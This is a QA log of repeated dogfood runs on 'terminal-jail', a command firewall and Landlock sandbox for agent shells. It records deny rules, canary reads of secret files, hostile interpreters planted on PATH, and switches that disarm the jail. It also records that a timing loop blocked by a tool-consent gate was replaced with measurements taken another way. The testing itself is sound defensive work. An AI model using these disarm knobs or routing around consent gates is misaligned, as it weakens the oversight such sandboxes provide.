- **L4b/L4c** invoked `plugin/terminal_jail/interruptor/interruptor_bridge.py` — one directory too deep.
  `FileNotFoundError`, rc=0 because the pipeline swallowed it. The real path (and the one every doc
  uses, including `docs/dogfood/diagnostics.md:184`) is `plugin/terminal_jail/interruptor_bridge.py`.
  **Not a product finding**; the §3a2 arm (correct path) ran four-for-four.
- **L9** could not discriminate (see 22.2) and was replaced rather than reinterpreted.
- The `stat` echo lines inside the decisive arm printed `home=751 dir=751 file=751` etc. for the wrong
  pair on the first two lines before settling on `modes: 751 755 644`; the authoritative modes are the
  ones in 22.2 (home 751, canary dir 755, canary file 644) plus `~/.local` 700 and loader 775 measured
  separately.

### 22.5 Install leg (bunker-qa.sh) — what it proved and what it could not

`status`: server `bunker-mvp`, `bunkerd=active docker=yes act=no uidmap=yes`. `launch` → agent
`d6035ac5`; `collect` synced 15 rows and reported the battery still running, so the agent was left to
its TTL rather than destroyed from under a live battery. `fresh-install` **OK** (`Successfully installed
PyYAML-6.0.3 terminal-jail-1.3.3`, artifact `/home/bunker-d6035ac5/tools/venv/bin/terminal-jail`) → a
fresh machine gets a working command. `tests` **FAIL** at
`plugin/test_install.py::test_successful_install`, which passes locally (`. [100%] 1 passed in 0.54s`);
the captured `detail` is truncated at 1 517 B before the assertion, so no root cause is claimed beyond
the environment dependency already filed as `QA-TERMINAL-JAIL-32` (unzip on the wheel path).

### 22.6 Timing, harvested from the arms rather than a separate harness

`terminal-jail true` 251/260/269/250/253 ms (median 253) vs bare `true` 3/4/3/3/4 ms; bridge evaluate
22–23 ms; capability probe 283 ms; drift probes 93/89 ms; a blocked command 140 ms. ~250 ms of wrap
overhead per command is the known figure (`TJ-DF-048`), no regression appeared, and nothing here
justifies a profile — so no `PERF-<n>` row was filed. A standalone timing loop was attempted earlier in
the session and refused by the tool-consent gate; the numbers above come from instrumentation inside the
dogfood arms, which is the better provenance anyway because it measures the thing while it is being used.

## 23. Run 2026-11-14 — the deny-by-default recipe, and the rule that was never armed

Tick `terminal-jail-dogfood-2026-11-14-10-01-04`, checkout `489bbd4` = `origin/main` (clean, 0/0).
Angle: `docs/quickstart.md:543`, the paragraph that tells a user how to get deny-by-default. Finding
`TJ-DF-066`.

### 23.1 How the arms were isolated (and the one that contaminated itself)

Every user-rule arm ran with `TERMINAL_JAIL_INTERRUPTOR_RULES_DIR` pointed at an **empty** scratch dir
(`…/tj-dogfood-20261114/empty-sys`, 0 rule files) and `TERMINAL_JAIL_INTERRUPTOR_USER_RULES_DIR` at a
fixture dir, with `MODE=enforce` and `TERMINAL_JAIL_LANDLOCK=0` so the filesystem tier could not confound
a rules result. The 55 engine rules are hardcoded, so an empty system dir still yields the real builtin
allow/block ladder — the drift probe confirms `engine: 55 rules (36 block / 9 sandbox / 10 allow)`.

Contamination worth recording: those four variables were **exported** for the catch-all arm and stayed
in the persistent shell. The next hyperfine pass, which was meant to measure the wrap, measured a
catch-all *block* instead (`true` → `block/user-deny-by-default`, rc 126) and came back at 126 ms —
a 2× "win" that was entirely an artifact. Lesson: `unset` (or prefix with `env -u`) before any timing,
and treat a suspiciously fast wrap number as a leaked deny rule until proven otherwise.

### 23.2 The deny-by-default recipe, verified line by line

Catch-all at `priority: 1`, `match: {type: pattern, pattern: "."}`, `action: block`:
`date` → `block/user-deny-by-default` rc 126; `echo hello` → `allow/allow-echo` rc 0; `ls /tmp` →
`allow/allow-ls` rc 0. Builtin allows (500) outrank the user catch-all (1) exactly as the quickstart
says; that claim is not just documented, it is the observed ordering.

### 23.3 The refusal a broken rule file earns (contrast for the finding)

`priority: critical` in a catch-all file did not silently degrade — it refused the whole file and
blocked everything:

```
terminal-jail: REFUSING rule file …/usr-badschema/rules.d/99-catchall.yaml: rule #1
(user-catchall-broken): field priority must be an integer, got str ('critical') — fix the field type
(the rules in this file are NOT loaded)
… fail-closed: blocking command (enforce mode)                                             rc=126
```

So the loader validates the *types of the keys present* and fails closed on them; the hole is a
well-formed key carrying an unknown *value* (§23.4). That contrast is what makes `TJ-DF-066` narrow and
worth fixing rather than a general distrust of the loader.

### 23.4 Dead-rule A/B (the finding)

Fixtures `usr-pattern/` and `usr-regex/`, one line apart:

```
type: pattern, pattern: "^date$"   → block / user-block-pattern-type   BLOCKED rc 126
type: regex,   regex:   "^date$"   → allow / rule_id null              ran     rc 0, stderr silent
```

`regex` is a legal *field* name in the same block (`rules.py:187-210`), which is why a user types it;
`matcher.py:157-159` has no handler for it and returns `MatchResult()` (no match), so the rule never
fires. `rules.py:183-184` records this as a known no-op in a source comment. The drift probe over the
same dir prints `drift=0 … non-builtin=1` and names `user-block-regex-type` as a present extension rule,
i.e. every operator surface a user could consult says the rule is fine. Filed as `TJ-DF-066` with both
remedies (a stderr warning like the one `9020095` added for `action`; a drift-probe flag for a
handler-less `match.type`) plus the docs half (`quickstart.md:543` never names the vocabulary nor points
at `scripts/rule-pack-tool.py schema`).

### 23.5 Containment and the stale installed build

Canary `…/tj-dogfood-canary/secret.txt` (755/644, readable from the host): denied by default on **both**
the checkout CLI and the installed 1.3.3 (rc 1, `Permission denied`), printed with
`TERMINAL_JAIL_LANDLOCK=0` on both (rc 0). The tier is real on the installed path even though that build
still prints the `TJ-DF-064` "tier not applied" warning — the fix `ae8524e` is in HEAD, the host install
is from 2026-11-10 and predates it. Deploy note, not a row: re-run `install.sh`.

Containment caveat that changed the report: those arms all used **explicit paths**. `type -a terminal-jail`
shows `/tmp/tj-test-pack2/terminal-jail` (1.2.0) *first* on PATH, ahead of the 1.3.3 install, and that
binary refuses **every** command with `COMMAND BLOCKED — interruptor-bridge-unavailable` rc=126 — not
waivable (`TERMINAL_JAIL_LANDLOCK=0` gives the same box), only `--no-interruptor date` works (rc 0, i.e.
the firewall has to be disarmed to use the product). Root cause is `~/.profile` carrying stale `/tmp` PATH
entries — the pending, owner-gated `OPS-TJ-001` (harness refuses `~/.profile` writes; `grep -c '/tmp/tj'
~/.profile` = 4 again today). The bridge defect itself (`TJ-DF-061`) is `complete` and fixed in code;
1.2.0 simply predates it, and the same shell runs fine through the 1.3.3 path. No new row.

### 23.6 Timing, and what the tier actually costs

`hyperfine --warmup 3 -r 20`, clean env: installed CLI with tier on **245.1 ± 7.8 ms**, checkout CLI
242.8 ± 6.0 ms, tier off (`TERMINAL_JAIL_LANDLOCK=0`) 178.0 ± 7.6 ms, sandbox off 250.2 ± 10.6 ms.
The fs tier costs **+67 ms** per invocation and `TERMINAL_JAIL_SANDBOX=off` saves nothing — the sandbox
launch is not the cost, the tier attach is. Same order as `TJ-DF-048`'s +120 ms (10-17); no regression,
nothing a user would feel, no `PERF-<n>` row.

### 23.7 Install leg

`bunker-qa.sh resolve` → `/home/kara/terminal-jail`; `launch` → agent `51fa2112` @ `bunker-mvp`
(ttl 4h, script 139 101 B). First collected cells: `launch` OK, five `toolchain-bootstrap` OK (go 1.27.4
discovered, venv+pytest, gcc/g++ wrappers, make 4.3, jq 1.8.2), `fresh-install` **OK**
(`Successfully installed PyYAML-6.0.3 terminal-jail-1.3.3`), `lint` N/A (no lint trigger declared).
Battery still running at report time; evidence `/tmp/bunker-qa-evidence-20261114T101500Z-2836405.jsonl`.
## 24. Run 2026-11-14 fire 5 — the modify path dies with `rc=126` and bash says it, not terminal-jail

The allow path was walked again and holds (four documented verdicts, containment canary denied, fail-closed refusals
readable). The finding of this run is on the **auto-sandbox (modify)** path, the one the README sells as "builds run
sandboxed".

### 24.1 The shape

`terminal-jail make ok` in a directory with `ok: @echo PAYLOAD-RAN` on a default launch (all nine `TERMINAL_JAIL_*`
unset) gives `rc=126`, empty stdout, one structured verdict event that reads like success
(`{"event":"verdict","action":"modify","rule_id":"auto-make","reason":"Command modified by auto-sandbox"}`), and then:

```
bash: line 1: /home/kara/.hermes/hermes-agent/venv/bin/python3: Permission denied
```

No line on any surface says the command did not run, or that the sandbox could not provide the interpreter.

### 24.2 Why it happens here and not in the test

`/home/kara` is `drwxr-x--x`, but `/home/kara/.hermes` is `0700`, and this host's `python3` resolves inside it. The
rewrite splices a bare `python3` (visible by driving the bridge directly: `unshare --user --pid --fork
--kill-child=SIGKILL bash -c "python3 <landlock-loader.py> -- <cmd>"`), the preflight confirms it resolves **before**
the Landlock domain is installed (`standalone/terminal-jail:1449-1487` is the tier branch, `:1267`/`:1280`/`:1294` are
the named verdicts that never fire), and then the exec hits the tier. The test that pins the promise,
`plugin/test_modify_preflight.py:291`, denies via a mode-`0644` shebang target with a stubbed `unshare` — the pre-tier
shape. Same lesson as §9.1: a fix that only covers the shape it was built for.

The switch is the tier, not the cwd and not the binary: tier off → `rc=0 PAYLOAD-RAN`; the installed `1.3.3` →
`rc=0` only because its loader is unreadable and the tier degrades silently. And `TERMINAL_JAIL_PYTHON=/usr/bin/python3`
changes nothing — the pin is ignored (live evidence for the pending `RELEASE-TJ-021`).

### 24.3 Audit trail

`probe12` captured every byte of stderr for a launch that never starts its payload: **one** JSON event (the verdict),
**zero** outcome/exit-status events, two human lines. The trail cannot distinguish "ran inside the sandbox" from "never
ran", which is the diagnosability half of the same defect.

### 24.4 Timing

The wrapper costs ~250 ms warm vs ~265 ms cold on a loaded 16-core host; the tier attach is +67 ms of it — same order
as §23.6 and `TJ-DF-048`, and cold-vs-warm shows no page-cache cliff. Nothing a user would feel, so no `PERF-<n>` row.

### 24.5 Install leg

`bunker-mvp:8765/health` → **000** this fire, and the battery on file ran at `489bbd4` while the product moved at
`88cf92f`/`a48809c`. Filed `TJ-DF-069` (SKIPPED-install-bunker) rather than pass the leg silently.

## 25. Run 2026-11-17 — v1.3.4's claims driven as a stranger, and the egress tier measured

Run: `terminal-jail-dogfood-2026-11-17-11-52-37`, HEAD `9aff5bd` (= `origin/main`). The previous three
runs (2026-11-14) walked the deny-by-default recipe, the fail-closed axis and the modify path; this one
takes the surface v1.3.4 changed and drives it the way an operator adopting the release would.

### 25.1 Three rig bugs before an honest signal measurement

Signal handling cost three iterations because two of them produced results that *looked* like product
defects and were not:

- `"$BIN" cmd &` inside a non-interactive script: bash sets `SIG_IGN` for SIGINT/SIGQUIT on asynchronous
  jobs when job control is off, so `kill -INT` was a no-op and the "surviving payload" was my own
  un-killed sleeper.
- `setsid "$BIN" cmd &`: `setsid(1)` **forks**, so `$!` is a short-lived parent, `kill -- -$!` targets a
  group that no longer exists, and `wait` returns the parent's status (0) instead of the wrapper's.
- The design that measures the real thing: `set -m` in the harness (async job = its own process-group
  leader, `$! == PGID`), `kill -INT -- -$pid` for the Ctrl-C arm, `kill -TERM $pid` for the supervisor
  arm, and a **unique payload duration** (`sleep 143`) counted with `pgrep -f` so leftovers from an
  earlier arm cannot be mistaken for this arm's orphans.

Result once measured honestly: SIGINT → `rc=130`, SIGTERM → `rc=143`, **zero** surviving payload
processes in both arms. Containment is `--die-with-parent`, so a killed wrapper does not leave the
jail behind. This is a property scripts depend on, and it holds.

Lesson for the next fire: a "survivors" count is only evidence if the kill is proven to have landed —
print `kill -0` on the target before counting.

### 25.2 Why `echo` — not `hostname` — proved the block control wrong the first time

The first control arm used `type: pattern, pattern: '^echo MARKER-BADTYPE$'` and did **not** block.
That looks like a broken rule engine; it is not. `allow-echo` is a builtin **allow** at priority 500
(`plugin/terminal_jail/rules/00-builtins.yaml:620`) and the engine evaluates layers before user rules
(`decider.py` §"Layer 4: user rules"), so a builtin allow wins over a new-id user block — which the
docs state (`docs/quickstart.md:544`, "denies everything the built-in allow rules do not already
match"). Re-running the control on `hostname` (no builtin allow) gave `rc=126` and
`"layer":"user"`. **Choose an unlisted command when testing a block rule**, and read the layer in the
verdict before calling the engine dead.

### 25.3 Capability line vs applied line

On a `/tmp`-rooted HOME the installer reports `fs tier CAN engage and net (egress) tier CAN engage`,
while a wrapped script reports `filesystem tier not applied (no caller-writable ungranted path for the
enforcement probe)` on the same host. Both sentences are true — one is a capability probe, the other a
proof-of-enforcement refusal (`interruptor/landlock.py:507-509`, pinned by `test_landlock.py:1793`) —
but the pair reads as a contradiction. Operator rule: when the runtime says `not applied`, the tier is
**not** protecting anything for that launch, whatever the installer said; the egress tier, when it
does apply, prints `kernel egress tier APPLIED`.

### 25.4 The fresh-machine red was a test premise, not the product

The battery's `tests` cell failed on agent `db56b071`; the ledger truncates `detail`, so the failing
test had to come from `qa-logs-4189068/tests.log` on the agent (pull **before** destroy — a destroyed
agent is the only copy). Name: `plugin/test_install.py::test_release_wheel_install_without_unzip_uses_python_zipfile`,
`FileNotFoundError: .../testbin/unzip`, line 271. `_setup_full_testbin` → `_link_tools` symlinks only
tools `shutil.which()` finds, and the test then unlinks `unzip` without `missing_ok`. The dev host has
`/usr/bin/unzip`; a clean image does not. Red-proved locally by running the single test with a PATH
that has no `unzip` (`1 passed` → `1 failed`), which is what makes this a product-side row
(`TJ-DF-071`) rather than a harness artifact. `pytest -x` stops the suite at 3 %, so this one premise
is enough to keep every fresh-machine battery red.

### 25.5 Install leg

`bunker-qa.sh resolve` → `/home/kara/terminal-jail`; `launch` → agent `db56b071` @ bunker-mvp (ttl 4h).
`fresh-install` **OK**: `Successfully installed PyYAML-6.0.3 terminal-jail-1.3.4` — installability of
1.3.4 on a machine that has never seen the project is proven. `toolchain-bootstrap` ×7 OK, `lint` N/A
(no lint trigger declared). `tests` FAIL (attributed, §25.4). The battery was still running at report
time; cells not yet reached are named as such in the log entry rather than implied green.

### 25.6 Timing

`hyperfine --warmup 3 -r 20` on a host at load 16.5–18.6 (16 cores): p50 441.9 ms (mean 454.7 ± 116.9)
for the wrapper at default tier, p50 383.9 ms with the egress tier on, and 250–290 ms across five
sequential first-runs. The σ is a third of the mean — load contamination, not a product signal; the
sequential series reproduces the ~245–256 ms every earlier run measured. Nothing user-noticeable, no
PERF row, `PERF-003` still owns the residual.

## 26. Run 2026-11-20 — the interpreter-resolution contract verified live, and the two lies the surface still tells

Context: HEAD `e67e07e`, v1.3.4, two fresh `./install.sh --no-path` installs, the
installed CLI driven with a clean PATH. This section explains the three things the
2026-11-20 dogfood established, in the order a debugger needs them.

### 26.1 The modify-path refusal is now real, and here is the exact shape that triggers it

`_tj_modify_tier_head_prepare` (standalone/terminal-jail:1345) extracts the rewrite
payload's head token, splices an explicit `TERMINAL_JAIL_PYTHON` over it, and PROVES
the interpreter starts inside the Landlock domain in the un-namespaced caller
context (:1330-1342 explains why: the loader's enforcement proof needs a
caller-owned ungranted probe path — `/run/user/<uid>` — that a nested
`unshare --user` hides behind the overflow uid; the real attach is un-namespaced
too, and Landlock inherits across the namespace). When the proof fails the launch
exits 2 with the one-line verdict at :1370. The shape that makes it fire:

- the interpreter must be a **real file** (a copied venv ELF, a `--copies` venv) — a
  symlink is evaluated at its FINAL inode, so `python3 -> /usr/bin/python3` is
  granted and runs (control arm f4);
- it must resolve from PATH into a tree the tier's read allowlist denies — a
  credential surface (`~/.hermes`, `~/.ssh`, …) under a home that is NOT itself
  covered by a grant (see 26.2);
- the command must be an auto-sandbox class (`make`, `pytest`, `cargo`, …) so the
  engine splices the tier tail at all.

Measured flagship: `terminal-jail make ok` with `<home>/.hermes/bin/python3`
(copied ELF) first on PATH → rc=2, stdout empty, verdict names the interpreter, its
resolved path, the blocked command, and both remedies. The 2026-11-14 symptom
(rc=126 + raw `bash: … Permission denied` leak) is gone.

### 26.2 The rig trap that produces false "the tier doesn't refuse" readings

`build_layout` grants the kernel tmpdirs (`/tmp`, `/var/tmp`, `$TMPDIR`) as WRITE
roots by default. Any hostile interpreter placed under `/tmp/...` — including inside
a fake HOME there — sits inside a granted ancestor and the tier executes it. A
layout dump of exactly that shape prints `hostile-covered-by: ['/tmp']`. Every
"the hostile python3 ran fine under the tier" reading from a /tmp-based rig is an
artifact of the rig, not a product property. The 2026-11-20 run burned three arm
sets on this before moving the fake home to `/home/kara/tj-df-1120/home-b`.
Corollary: `/run/user/<uid>` is the only probe-host candidate that survives on this
harness (XDG_RUNTIME_DIR is set, `/run/user/1000` is caller-owned), which is also
why the canary cat-denial works: `/run/user/1000` is ungranted and the mapped
payload cannot write it.

### 26.3 The in-launch "not applied" warning is now PROVEN false in the tiered shape

The decisive instrument is a canary Makefile target that cats a mode-600 file at
`/run/user/1000/tj-canary`:

- default tier → `Permission denied`, make Error 1 (rc=2) — the kernel enforced the
  allowlist INSIDE the launch;
- `TERMINAL_JAIL_LANDLOCK=0` → the file reads fine (rc=0).

Same launches print `WARNING: Landlock filesystem tier not applied (no
caller-writable ungranted path for the enforcement probe); commands run unchanged
without kernel filesystem enforcement`. Both halves of that sentence are wrong for
this shape: the tier IS applied (by the un-namespaced trampoline, inherited into
the namespace), and the payload's filesystem behavior DID change. The warning
comes from the loader's own second attach attempt inside the namespace
(standalone/landlock-loader.py:113-124), which fails its probe because the
mapped/overflow payload uid cannot host the enforcement probe at
`/run/user/<uid>`. The fs tier has no success notice (the net tier prints
`kernel egress tier APPLIED`; there is no fs twin), so the only signal a tiered
launch emits is the false one. Filed as TJ-DF-072. Until it lands: trust the
canary, not the warning.

### 26.4 The broken-pin refusal names the cause but shows the wrong box

With a broken explicit pin and the firewall ON, the bridge (same pinned
interpreter) fails first, so `_interruptor_evaluate` (:555) fails closed and the
user sees the `interruptor-bridge-unavailable` box (:565) — whose Fix text says
`run ./install.sh … or set TERMINAL_JAIL_BRIDGE` — plus two raw bash exec-noise
lines (:347-348) and, after the box, the honest fault note (:383-390). The
documented `interpreter-unavailable` box (:392-414) is only reachable when a
bridge verdict SUCCEEDS, i.e. never for the fault it was built to name. Filed as
TJ-DF-073. Read the fault note (it names pin + cause + no-silent-fallback); ignore
the box's Fix text when `TERMINAL_JAIL_PYTHON` is set.

### 26.5 Host-class drift recorded 2026-11-20

Kernel 7.0.0-43 denies `setgroups` inside unprivileged user namespaces (AppArmor
`unprivileged_userns`); the installer's fs-isolation probe now answers `DEGRADED:
mapped launch failed (unshare: setgroups failed: Operation not permitted)` with
the sysctl remedy, and 2026-11-17-era measurements of WORKING mapped launches on
this host no longer reproduce. The auto-sandbox therefore runs the mapping-less
prefix (payload effective uid 65534). Product behavior is honest at every layer —
this entry exists so the next fire does not read the DEGRADED line as a product
regression.

### 26.6 Timing

Loadavg 28-33 (16 cores): tier-on allow 374.7 ± 67.1 ms (min 289.6), tier-off
255.7 ± 133.6 ms (min 174.2), modify path 681.6 ± 230.3 ms (min 442.6, includes
namespace + tier + the new proof). CPU-time delta tier-on vs off ≈ 30 ms. Same
floors as every earlier fire; no PERF row.

## 27. Dogfood 2026-11-23 — the pin/preflight gap, the fixed-name /tmp fixture, and the PERF-005 user-seat A/B (HEAD 838a0d5f)

Angle: the fixes landed after the 2026-11-20 walk (TJ-DF-072/073, TJ-REVIEW-076/077,
README-016, PERF-005) driven from a fresh user seat on an installed 1.3.4.
Full report: docs/dogfood/2026-11-23-pin-preflight-and-fresh-suite.md; arm
transcripts: .coding-hermes/evidence/2026-11-23-pin-preflight/ARMS.md.

The four recent fixes all verify live (interpreter-unavailable box on a broken
pin; net-tier modify tail under a coverable pin runs the payload; the refusal
remedy names grant coverage; net-tier denial measures errno 13 EACCES vs the
ECONNREFUSED control). Two new defects: TJ-DF-077 — with TERMINAL_JAIL_PYTHON
set, the modify-path preflight validates the pin while the payload's own argv[0]
still resolves via PATH inside the sandbox; an un-coverable payload interpreter
(harness venv python3) then starts and dies with a raw "Failed to import
encodings" fatal error, rc=1, no named verdict — reachable by following the
product's own remedy text. TJ-DF-078 — the f95ec9a0 canary test writes a FIXED
/tmp/secret600 and never unlinks it; on a host-shared /tmp (bunker-las-02) a
stale mode-600 file from a prior agent uid reds every later suite run in fixture
setup (tests, ci-pass native+act, chaos-resource), while the dev host passes.
Mechanism evidence: bunker exec ls -la shows /tmp/secret600 owned by
bunker-73676ddd dated Nov 22 16:42.

Perf: paired A/B, one window (loadavg 48-49/16c): HEAD 352.1 ms ± 74.2 vs
pre-PERF-005 control (195777fb^) 370.8 ms ± 52.8, ratio 1.05 ± 0.27 — the
wrapped plain-allow path is unchanged and sits at the recorded tier-on level; a
608 ms single window at load ~45 was discarded as load noise. bench_bridge.py at
HEAD is VOID under load (its own TJ-GAP-084 guard: one-shot small p50 227.0 ≥
ceiling 200, rc=1, loadavg 44.4); resident p50 9-29 ms. The quiet-window (<8)
re-measurement stays unmeasured — load never dropped below ~35 all session.

Install leg PASSED on the only ONLINE host (bunker-las-02, /tmp HOST-SHARED
caveat named): fresh-install OK (PyYAML 6.0.4 + terminal-jail 1.3.4), upgrade
v1.3.3→HEAD clean, 24 evidence rows committed under
.coding-hermes/evidence/qa-20261123T190946Z/; agent destroyed, 0 residue.
bunker-mvp refused the launch on its own disk admission (97% > 94%); the other
four bunker hosts were OFFLINE.

## §28 — 2026-11-29: fresh-user quickstart at the PERF-006/007 head; the install leg's real blocker is the harness transport

**What this run established (HEAD d1f02867, ticks' perf fixes landed the same day).** A fresh-user
walkthrough on this host reproduced every documented contract that matters: checkout install rc=0
(1.3.4, ceiling line "fs tier CAN engage and net (egress) tier CAN engage", ABI 8), PID-namespace
inequality (4026531836 → 4026534436, `proc_view=private`, `NSpid 6`, `NoNewPrivs 1`), the 126 block
with boxed provenance, identity scrub (`nobody nobody /nonexistent`), the bridge's exact documented
allow/block transcripts, and the drift probe (`drift=0`, rc=0). The fs Landlock tier is genuinely
enforced: the mode-600 canary at `/run/user/1000/tj-canary` is denied under the default tier and
readable under `TERMINAL_JAIL_LANDLOCK=0`, on both the plain-allow path and the auto-sandbox (`make
canary`) path; the net tier's opt-in denial is a kernel EACCES on connect(), not an interruptor verdict.

**§28.1 — the knob name and the rig traps (for future probes).** Two probe errors burned arms this
run and are rig, not product: (a) the fs-tier disable knob is `TERMINAL_JAIL_LANDLOCK` — the short
`LANDLOCK=0` is silently ignored, so a "tier-off" arm keeps the tier on and reads as "denied both
ways"; (b) `hyperfine <bin> echo x` treats each positional as a SEPARATE benchmark and measures the
bare binary (usage banner, rc=2) — pass one quoted command string. Also deliberate, not a bug: a
launch whose workdir is `$HOME` refuses to grant HOME wholesale as the workdir and prints the true
"Landlock filesystem tier not applied (working directory or HOME unavailable)" warning while commands
still run rc=0.

**§28.2 — TJ-DF-080, the remedy-to-dead-end class (product).** The unpinned auto-sandbox refusal is
correct and named (uv-venv `python3` not coverable, rc=2). Following its own remedy #1
(`TERMINAL_JAIL_PYTHON=/usr/bin/python3`) passes the preflight and then dies RAW:
`/usr/bin/python3: can't open file '<install>/landlock-loader.py': [Errno 13] Permission denied`,
rc=2, no `terminal-jail:` line. `TERMINAL_JAIL_LANDLOCK=0` runs rc=0 — the tier is the denier. The
loader-readability check (`standalone/terminal-jail:1338`, `landlock.py:1238`) only sees the
UNRESTRICTED engine context; the attached domain's allowlist denies the loader's own in-namespace
re-attach when the install root (here `~/.hermes/cache/scratch/...`) is outside the grant set —
`~/.hermes` is deliberately not granted (`landlock.py:836-840`), and `/tmp` installs never showed it
because temp dirs ARE granted. Same contract class as TJ-DF-077 (a documented remedy leading into a
raw crash), one stage later: there the payload interpreter, here the tier's own loader.

**§28.3 — TJ-DF-079, the fresh-machine leg's real blocker (harness).** The mandatory install leg was
exercised end-to-end twice (2026-11-26 and this tick) and both died identically:
`bunker-qa.sh: line 979: /usr/bin/timeout: Argument list too long` at repo-sync, then
TEARDOWN-GONE. Hosts are healthy (las-02 :10001 = 404, las-03 :10001 = 400, bunker-mvp spawned agent
c24df780 and the harness destroyed it). Root cause is a one-line transport shape: `sync_repo`
base64s the tracked-but-ignored path list and splices it TWICE into the remote script string, so the
ssh argv word is 2×71,420 = 142,865 chars against the kernel's 131,072 per-argument ceiling — E2BIG.
Measured: 53,564 raw list bytes (1,050 of 1,056 entries = `.gitreins/history`, growing with every
judge run), threshold 49,152 raw; a single 71,420-char copy executes fine, the doubled copy
reproduces the exact error rc=126. The harness already adopted the fix pattern for its run script
(stdin, not argv, `:5626-5636`); the sync list simply never got it. Until then, every fresh-machine
leg for this repo — dogfood and QA alike — fails before the first install cell, and TJ-DF-069's
"bunkerd unreachable" framing is superseded by this measured, host-independent blocker.

**§28.4 — perf.** Nothing user-noticeable: warm one-shot 243-319 ms at loadavg ~15 (the recorded
tier-on floor — 352 ms at loadavg 48 on 2026-11-23), cold 0.32-0.40 s, startup floor 0.03 s,
resident bridge p50 4.3-5.9 ms (at or below the PERF-006 figure). No PERF row; the numbers live in
`docs/dogfood/2026-11-29-quickstart-and-install-transport.md` and the perf table in the dogfood log.

